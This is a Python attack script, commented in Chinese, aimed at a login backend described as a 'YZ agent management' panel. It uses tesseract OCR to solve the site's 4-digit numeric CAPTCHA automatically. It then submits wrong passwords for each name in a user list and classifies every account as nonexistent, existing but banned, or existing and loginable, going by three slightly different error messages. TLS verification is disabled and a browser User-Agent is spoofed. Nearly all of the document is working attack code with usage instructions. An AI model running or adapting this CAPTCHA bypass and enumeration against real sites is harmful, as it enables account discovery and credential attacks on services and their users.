#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# YZ 代理管理后台：/api/login 用户名枚举 + /api/captcha 4 位数字验证码 OCR（tesseract）
# 用法: python yz_login_enum_ocr.py https://dl.example.com users.txt
# 依赖: requests ; 系统装 tesseract + ImageMagick(convert)
# 说明: 整理后的可复现版本；原探针在同会话取码后提交，稳定触发三种提示文案。

import sys, os, re, time, subprocess, tempfile
import requests

BASE = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else 'https://dl.example.com'
USERFILE = sys.argv[2] if len(sys.argv) > 2 else 'users.txt'

# 三种文案 —— 差别极小，必须精确匹配
MSG_BANNED   = '\u4f60\u65e0\u6cd5\u767b\u5165\u6b64\u7f51\u7ad9'   # admin -> 存在但被禁/非代理身份
MSG_PW_WRONG = '\u8d26\u53f7\u6216\u5bc6\u7801\u4e0d\u6b63\u786e'   # yz888/test01 -> 存在且可登录
MSG_NO_USER  = '\u8d26\u53f7\u6216\u5bc6\u7801\u8f93\u5165\u9519\u8bef'  # 随机账号 -> 不存在

UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'

s = requests.Session()
s.headers.update({'User-Agent': UA, 'Accept': 'application/json, text/plain, */*',
                  'X-Requested-With': 'XMLHttpRequest', 'Referer': BASE + '/'})


def warmup():
    """访问首页建立会话（验证码与会话绑定）"""
    try:
        s.get(BASE + '/', timeout=15, verify=False)
    except Exception as e:
        print('[warn] warmup failed:', e)


def ocr(png_bytes):
    """ImageMagick 放大+灰度+二值化，再 tesseract 只认数字"""
    with tempfile.TemporaryDirectory() as d:
        p1 = os.path.join(d, 'a.png'); p2 = os.path.join(d, 'b.png')
        open(p1, 'wb').write(png_bytes)
        subprocess.run(['convert', p1, '-resize', '400%', '-colorspace', 'Gray',
                        '-threshold', '55%', p2], check=True)
        out = subprocess.run(['tesseract', p2, '-', '--psm', '7',
                              '-c', 'tessedit_char_whitelist=0123456789'],
                             capture_output=True, text=True).stdout
        digits = re.sub(r'\D', '', out)
        return digits if len(digits) == 4 else None


def get_captcha():
    for _ in range(3):
        r = s.get(BASE + '/api/captcha', timeout=15, verify=False)
        if r.status_code == 200 and r.content[:4] == b'\x89PNG':
            c = ocr(r.content)
            if c:
                return c
        time.sleep(0.5)
    return None


def classify(username):
    cap = get_captcha()
    if not cap:
        return 'CAPTCHA_FAIL', None
    data = {'username': username, 'password': 'zzWrongPw_%d' % int(time.time()),
            'captcha': cap, 'fingerprint': 'probe'}
    r = s.post(BASE + '/api/login', data=data, timeout=15, verify=False)
    try:
        j = r.json(); m = str(j.get('message', ''))
    except Exception:
        m = r.text[:200]
    if MSG_BANNED in m:
        return 'EXISTS_BANNED', m
    if MSG_PW_WRONG in m:
        return 'EXISTS_LOGINABLE', m
    if MSG_NO_USER in m:
        return 'NOT_EXIST', m
    return 'UNKNOWN', m


if __name__ == '__main__':
    warmup()
    with open(USERFILE, encoding='utf-8') as f:
        users = [x.strip() for x in f if x.strip() and not x.startswith('#')]
    for u in users:
        tag, msg = classify(u)
        print('%-22s %-16s %s' % (u, tag, msg))
        time.sleep(0.8)